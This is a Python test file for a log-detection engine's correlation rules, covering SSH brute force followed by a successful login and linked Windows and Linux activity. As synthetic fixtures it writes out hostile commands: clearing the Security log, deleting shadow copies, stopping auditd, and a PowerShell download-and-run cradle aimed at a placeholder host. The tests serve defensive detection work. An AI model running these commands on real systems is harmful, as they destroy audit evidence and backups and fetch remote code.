"""SYNTHETIC source-time, account, endpoint, risk and correlation regressions."""

import unittest
from dataclasses import replace
from datetime import timedelta

from backend.app.detection.engine import run
from backend.app.detection.config import validate
from backend.app.detection.correlation import pair_finding
from backend.app.detection.rules import finding
from backend.tests.detection_fixtures import BASE, linux, windows


def findings(events, config=None):
    return run(events, config, correlate=True, now=BASE)["findings"]


def rule(events, rule_id, config=None):
    return [f for f in findings(events, config) if f.rule_id == rule_id]


def success(seconds=3, **changes):
    return linux(seconds, MESSAGE="Accepted password for synthetic-alice from 192.0.2.10 port 54321 ssh2", **changes)


class AuthenticationCorrelationTests(unittest.TestCase):
    def test_failures_then_success_maps_supported_behaviors(self):
        result = rule([linux(0), linux(1), linux(2), success()], "CORR-AUTH-001")
        self.assertEqual(len(result), 1)
        self.assertEqual(len(result[0].evidence), 4)
        self.assertEqual(result[0].techniques, ("T1021.004", "T1110.001"))
        self.assertEqual(result[0].severity, "High")

    def test_below_threshold_and_success_only_are_negative(self):
        for events in ([linux(0), linux(1), success()], [success()]):
            self.assertEqual(rule(events, "CORR-AUTH-001"), [])

    def test_success_before_failures_is_not_followed_by_success(self):
        self.assertEqual(rule([success(0), linux(1), linux(2), linux(3)], "CORR-AUTH-001"), [])

    def test_equal_timestamp_does_not_establish_followed_by(self):
        failures = [linux(1, __CURSOR="synthetic-tie-" + str(i)) for i in range(3)]
        self.assertEqual(rule([*failures, success(1, __CURSOR="synthetic-success")], "CORR-AUTH-001"), [])

    def test_window_includes_boundary_and_excludes_microsecond_after(self):
        config = {"rules": {"CORR-AUTH-001": {"threshold": 2, "window_seconds": 10}}}
        self.assertEqual(len(rule([linux(0), linux(1), success(10)], "CORR-AUTH-001", config)), 1)
        self.assertEqual(rule([linux(0), linux(1), success(10.000001)], "CORR-AUTH-001", config), [])

    def test_missing_time_or_identity_cannot_correlate(self):
        failures = [linux(i) for i in range(3)]
        for other in (success(__REALTIME_TIMESTAMP=None), success(_MACHINE_ID=None, _HOSTNAME=None),
                      linux(3, MESSAGE="Accepted password for synthetic-alice from bad-ip port 22 ssh2")):
            self.assertEqual(rule([*failures, other], "CORR-AUTH-001"), [])

    def test_different_account_ip_or_endpoint_is_not_linked(self):
        failures = [linux(i) for i in range(3)]
        alternatives = [linux(3, MESSAGE="Accepted password for synthetic-bob from 192.0.2.10 port 22 ssh2"),
                        linux(3, MESSAGE="Accepted password for synthetic-alice from 192.0.2.11 port 22 ssh2"),
                        success(_MACHINE_ID="synthetic-other-machine")]
        for other in alternatives:
            self.assertEqual(rule([*failures, other], "CORR-AUTH-001"), [])

    def test_pam_session_open_cannot_substitute_for_ssh_acceptance(self):
        events = [linux(i) for i in range(3)] + [linux(3, MESSAGE="pam_unix(sshd:session): session opened for user synthetic-alice")]
        self.assertEqual(rule(events, "CORR-AUTH-001"), [])

    def test_success_ends_sequence_and_does_not_reuse_failures(self):
        events = [linux(i) for i in range(3)] + [success(3), success(4)]
        self.assertEqual(len(rule(events, "CORR-AUTH-001")), 1)

    def test_out_of_order_inputs_and_duplicate_execution_are_deterministic(self):
        events = [linux(i) for i in range(3)] + [success()]
        a = [f.fingerprint for f in findings(events)]
        b = [f.fingerprint for f in findings(list(reversed(events)))]
        self.assertEqual(a, b)

    def test_rule_can_be_disabled_independently(self):
        events = [linux(i) for i in range(3)] + [success()]
        self.assertEqual(rule(events, "CORR-AUTH-001", {"rules": {"CORR-AUTH-001": {"enabled": False}}}), [])

    def test_publickey_failures_then_success_do_not_claim_password_guessing(self):
        events = [linux(i, MESSAGE="Failed publickey for synthetic-alice from 192.0.2.10 port 22 ssh2") for i in range(3)] + [success()]
        self.assertEqual(rule(events, "CORR-AUTH-001")[0].techniques, ("T1021.004",))


class ActivityCorrelationTests(unittest.TestCase):
    def events(self):
        return [windows(0, Image="wevtutil.exe", CommandLine="wevtutil cl Security"),
                windows(1, Image="vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet")]

    def test_related_endpoint_and_account_produce_critical_prioritization(self):
        result = rule(self.events(), "CORR-ENDPOINT-001")
        self.assertEqual(len(result), 1)
        self.assertEqual(result[0].severity, "Critical")
        self.assertEqual(result[0].score, sum(p for _, p in result[0].risk_factors))
        self.assertEqual(set(result[0].techniques), {"T1685.005", "T1490"})

    def test_different_accounts_not_implicitly_linked(self):
        events = self.events()
        events[1] = windows(1, User="LAB\\synthetic-bob", Image="vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet")
        self.assertEqual(rule(events, "CORR-ENDPOINT-001"), [])

    def test_temporal_correlation_requires_every_contributing_timestamp(self):
        first = finding("LIN-AUTH-002", "SYNTHETIC", [linux(0), linux(1, __REALTIME_TIMESTAMP=None)])
        second = finding("LIN-SUDO-001", "SYNTHETIC", [linux(2)])
        self.assertIsNone(pair_finding("CORR-ENDPOINT-001", first, second, validate()))

    def test_entire_evidence_span_must_fit_window(self):
        first = finding("LIN-AUTH-002", "SYNTHETIC", [linux(0), linux(300)])
        second = finding("LIN-SUDO-001", "SYNTHETIC", [linux(601)])
        self.assertIsNone(pair_finding("CORR-ENDPOINT-001", first, second, validate()))

    def test_missing_account_does_not_invent_relation(self):
        events = [replace(event, account=None) for event in self.events()]
        self.assertEqual(rule(events, "CORR-ENDPOINT-001"), [])

    def test_single_event_triggering_multiple_rules_is_not_independent_activity(self):
        event = windows(ParentImage="WINWORD.EXE", CommandLine="powershell -c IEX (iwr https://example.invalid/SYNTHETIC)")
        result = findings([event])
        self.assertEqual({f.rule_id for f in result}, {"WIN-PS-001", "WIN-PROC-001"})

    def test_account_activity_across_distinct_endpoints(self):
        events = [self.events()[0], windows(1, Computer="SYNTHETIC-WIN-2", Image="wevtutil.exe", CommandLine="wevtutil cl Security")]
        self.assertEqual(len(rule(events, "CORR-ACCOUNT-001")), 1)
        self.assertEqual(rule(events, "CORR-ENDPOINT-001"), [])

    def test_windows_and_linux_accounts_need_explicit_aliases(self):
        events = [self.events()[0], linux(1, _COMM="sudo", SYSLOG_IDENTIFIER="sudo", MESSAGE="synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/bin/systemctl stop auditd")]
        self.assertEqual(rule(events, "CORR-ACCOUNT-001"), [])
        config = {"account_aliases": {"windows_sysmon:lab\\synthetic-alice": "synthetic-person",
                                      "linux_journal:synthetic-alice": "synthetic-person"}}
        self.assertEqual(len(rule(events, "CORR-ACCOUNT-001", config)), 1)

    def test_informational_failures_do_not_amplify_related_activity(self):
        event = self.events()[0]
        self.assertEqual(rule([event, linux()], "CORR-ACCOUNT-001"), [])

    def test_suppressed_base_rule_does_not_feed_activity_correlation(self):
        config = {"suppressions": [{"rule_ids": ["WIN-LOG-001"], "hostname": "SYNTHETIC-WIN", "reason": "Synthetic approved fixture"}]}
        self.assertEqual(rule(self.events(), "CORR-ENDPOINT-001", config), [])

    def test_correlation_suppression_requires_all_evidence_match(self):
        config = {"suppressions": [{"rule_ids": ["CORR-ENDPOINT-001"], "image": "*wevtutil.exe", "reason": "Only one side matches"}]}
        self.assertEqual(len(rule(self.events(), "CORR-ENDPOINT-001", config)), 1)

    def test_correlations_do_not_recursively_amplify_correlations(self):
        result = findings(self.events())
        self.assertEqual(len([f for f in result if f.kind == "correlation"]), 1)
